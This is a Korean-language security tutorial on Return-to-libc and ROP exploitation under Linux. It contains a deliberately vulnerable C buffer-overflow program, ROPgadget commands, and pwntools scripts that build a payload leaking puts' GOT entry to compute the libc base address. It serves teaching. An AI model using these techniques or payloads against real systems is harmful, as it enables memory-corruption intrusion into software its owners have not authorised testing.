---
title: "[보안] RTL / ROP"
slug: "rtl-rop"
category: "보안"
subcategory: "시스템 보안"
tags: [ROP, Linux]
visibility: public
draft: false
publishedDate: 2026-03-23
---

## RTL (Return to Libc)

### 개념

RTL은 사용자가 작성한 코드에 없는 함수를 호출하기위해 메모리에 이미 적재된 공유 라이브러리의 원하는 함수를 사용할 수 있는 기법이다. 또한 리눅스의 메모리 보호 기법 중 NX bit나 DEP를 우회하여 공격이 가능하다

### DEP와 NX

DEP는 운영체제가 메모리 페이지를 실행 불가능하게 표시하는 보호 기능이다. 실행 권한이 없는 스택이나 힙에 삽입된 명령어는 실행되지 않는다. NX는 이를 하드웨어에서 지원하는 페이지 보호 비트이며 Intel에서는 XD라고도 부른다. DEP는 운영체제의 보호 기능이고 NX는 그 구현에 쓰일 수 있는 하드웨어 기능이다.

### 취약한 코드와 스택 배치

```c
#include<stdio.h>
#include<unistd.h>

int main()
{
    char buf[128];
    read(0, buf, 256);
    return 0;
}
```

위와 같이 bof 취약점이 존재하는 코드가 있을 경우 가능하다

아래는 32비트 x86에서 인자를 스택으로 전달하는 단순한 예시이다. 실제 오프셋은 컴파일 결과와 보호 설정에 따라 달라지므로 확인해야 한다.

```text
[buf (128바이트)] + [저장된 프레임 포인터 (4바이트)] + [함수 주소 (4바이트)] + [복귀 주소 (4바이트)] + [첫 번째 인자 (4바이트)]
```

64비트 Linux의 System V 호출 규약에서는 첫 번째 정수·포인터 인자를 `rdi`로 전달한다. 따라서 주소 크기만 8바이트로 바꾸는 것으로는 충분하지 않고 레지스터를 설정하는 가젯과 스택 정렬을 고려해야 한다.

buf와 SFP에는 더미 값을 채워주고, RET에는 실행하기 원하는 함수의 주소 값을 넣어주면 된다

dummy 값은 왜 필요할까??

call 명령어로 정상적으로 호출된 함수는 다음에 실행할 주소를 스택에 쌓고 점프한다

하지만 RTL은 ret 명령어에 의해 강제로 점프하는 방식이다

여기서 dummy값은 원하는 함수를 실행하고 점프할 값을 의미한다

함수의 복귀 주소가 필요하지 않은 실습에서는 임의 값을 둘 수 있지만, 함수가 반환할 때는 유효한 복귀 주소가 필요하다.

만약 연속적인 공격을 원해서 함수 실행 후 다른 함수를 또 실행하고 싶으면, dummy값에 다음 함수의 주소를 넣어주면 된다

이를 **Chaining** 기법이라고 한다

* * *

## ROP (Return Oriented Programming)

\- **ROP (Return Oriented Programming)** : 버퍼 오버플로우 취약점에서 바이너리 내부에 존재하는 gadget(코드 조각)을 활용하여 호출 함수 및 인자를 조작하는 방법이다

\- **PLT (Procedure Linkage Table)** : 프로그램이 실행 중에 공유 라이브러리의 함수들을 호출하기 위해 사용하는 간접 점프 테이블임, 라이브러리의 실제 주소를 찾아 GOT에 저장한 후 그 주소로 점프함

\- **GOT (Global Offset Table)** : 프로그램이 실행되는 동안, 동적 링크된 라이브러리의 함수 주소는 GOT에 저장되며, PLT는 GOT를 통해 해당 주소를 참조함, 공격자는 호출을 다른 주소로 리다이렉트할 수 있다

가젯은 바이너리나 라이브러리에서 찾을 수 있다. ASLR이나 PIE가 적용되면 실행 시 주소를 파악해야 한다.

ROPgadget과 같은 도구를 이용하면 가젯을 찾을 수 있다.

GOT를 덮어쓰려면 해당 영역이 쓰기 가능해야 한다. Full RELRO가 적용된 경우 일반적으로 GOT 덮어쓰기가 차단된다.

### ROPgadget

```
# 기본적인 사용법이다, 여러가지 옵션을 붙일 수 있다
ROPgadget --binary [파일명] 

# 특정 가젯 찾기
ROPgadget --binary [파일명] | grep "pop rdi"
# 모든 가젯 리스트 보기
ROPgadget --binary [파일명] > gadgets.txt
# 문자열 찾기
ROPgadget --binary [파일명] --string "/bin/sh"
```

파일명에는 공격 대상이 되는 실행파일이나 공유 라이브러리 파일이 들어갈 수 있다

```
# 공격하려는 프로그램이 어떤 경로의 libc 파일을 사용하는지 모를 때
# 아래의 명령어로 확인 가능하다
ldd ./target


# 출력예시:
# libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007ffff79e2000)
```

### pwntools

ELF 파일에서 심벌과 가젯을 찾는 예시이다. 실제 실행 주소를 구하려면 대상 환경의 로드 주소를 별도로 확인해야 한다.

주소를 하드코딩으로 직접 입력할 수도 있지만, 보안기법이 걸리면 주소값이 변경될 수도 있기 때문에 ELF로 열어서 사용하는 것이 안정성 있다

```python
from pwn import *

# 1. ELF 객체 생성 (파일 로드)
e = ELF('./target')      	 # 메인 실행 파일
libc = ELF('./libc.so.6')    # 공유 라이브러리 파일

# 2. 라이브러리 내 '함수' 오프셋 찾기
system_offset = libc.symbols['system']
exit_offset = libc.symbols['exit']

# 3. 라이브러리 내 '문자열' 오프셋 찾기
# search는 찾은 모든 결과를 알려줌
# next()를 사용하면 가장 첫 번째로 찾은 결과를 가져온다
bin_sh_offset = next(libc.search(b"/bin/sh"))

# 4. 바이너리 혹은 라이브러리 내 '가젯' 찾기 (ROP 활용)
rop = ROP(e) # 또는 ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]

# --- 실제 공격 시 (주소 계산) ---
# 라이브러리의 실제 메모리 베이스 주소를 알아낸 뒤 대입한다.
# libc.address = [실제 leak된 주소]

# 실제 주소 = 베이스 주소 + 오프셋
system_addr = libc.address + system_offset
bin_sh_addr = libc.address + bin_sh_offset
```

같은 라이브러리에서 확인한 심벌의 오프셋을 사용하면 **라이브러리 베이스 주소 = 유출된 심벌 주소 - 해당 심벌 오프셋**으로 계산할 수 있다.

아래 코드는 주소 유출과 베이스 주소 계산 흐름을 설명하는 예시이다. `vulnerable` 실행 파일과 대응하는 `libc`는 제공되지 않으므로 그대로 실행해 검증할 수 없다. 실제 환경에서는 다음 조건을 먼저 확인해야 한다.

- `136`바이트 오프셋과 가젯·PLT·GOT가 대상 바이너리에 실제로 존재하는지 확인한다. PIE가 적용되면 실행 파일의 로드 주소도 필요하다.
- `recvuntil(b"A" * 128)`은 대상이 그 문자열을 출력할 때만 사용한다. 출력하지 않는 프로그램에서는 대상의 실제 출력에 맞춰 수신 부분을 바꿔야 한다.
- `puts`는 널 바이트에서 문자열 출력을 멈추므로 주소가 항상 6바이트 출력되는 것은 아니다. 출력 길이와 형식을 확인하고 상황에 맞게 읽어야 한다.
- 유출한 주소와 계산에 사용하는 `libc` 파일은 실행 중인 라이브러리와 일치해야 한다. 호출 규약에 맞는 스택 정렬도 확인한다.

```python
from pwn import *

# 1. 초기 설정
p = process('./vulnerable')    # 로컬 바이너리 실행
e = ELF('./vulnerable')        # 메인 바이너리 정보 로드
libc = ELF('./libc.so.6')      # 라이브러리 정보 로드

# 가젯 찾기 (RDI 레지스터를 제어하기 위함)
# ROPgadget --binary ./vulnerable | grep "pop rdi" 와 동일
rop = ROP(e)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0] # 필요할 때 스택 정렬에 사용

# ---------------------------------------------------------
# 단계 1: 라이브러리 함수의 '실제 메모리 주소' 유출 (Leak)
# ---------------------------------------------------------

# puts 함수를 이용해 puts 함수의 실제 주소가 적힌 GOT를 읽어옵니다.
puts_plt = e.plt['puts']      # puts를 실행할 주소
puts_got = e.got['puts']      # puts의 실제 주소가 저장된 장부(GOT) 주소
main_addr = e.symbols['main']  # 주소를 얻은 후 다시 돌아올 지점

# 페이로드 구성: puts(puts_got) 호출
payload = b"A" * 136           # Buffer(128) + SFP(8)
payload += p64(pop_rdi)        # RDI에 값을 넣겠다
payload += p64(puts_got)       # RDI = puts_got (출력할 데이터의 주소)
payload += p64(puts_plt)       # puts 실행 (GOT에 적힌 실제 주소가 화면에 출력됨)
payload += p64(main_addr)      # 프로그램 종료 방지: 다시 main으로 리턴

p.sendline(payload)

# ---------------------------------------------------------
# 단계 2: 베이스 주소(Base Address) 계산
# ---------------------------------------------------------

# 아래 수신은 대상이 A 128개와 주소 6바이트를 출력한다는 가정의 예시
p.recvuntil(b"A" * 128)        # 출력이 다르면 해당 환경에 맞게 수정
leak = u64(p.recv(6).ljust(8, b"\x00"))

# [핵심 공식] 베이스 주소 = 실제 주소 - 라이브러리 내 오프셋
libc_base = leak - libc.symbols['puts']

print(f"[+] Leaked puts() address: {hex(leak)}")
print(f"[+] Calculated Libc base: {hex(libc_base)}")

# 이 예시는 베이스 주소 계산까지만 다룬다.
```

## 참고 자료

- [Microsoft: Data Execution Prevention](https://learn.microsoft.com/en-us/windows/win32/memory/data-execution-prevention)
- [pwntools 문서](https://docs.pwntools.com/)
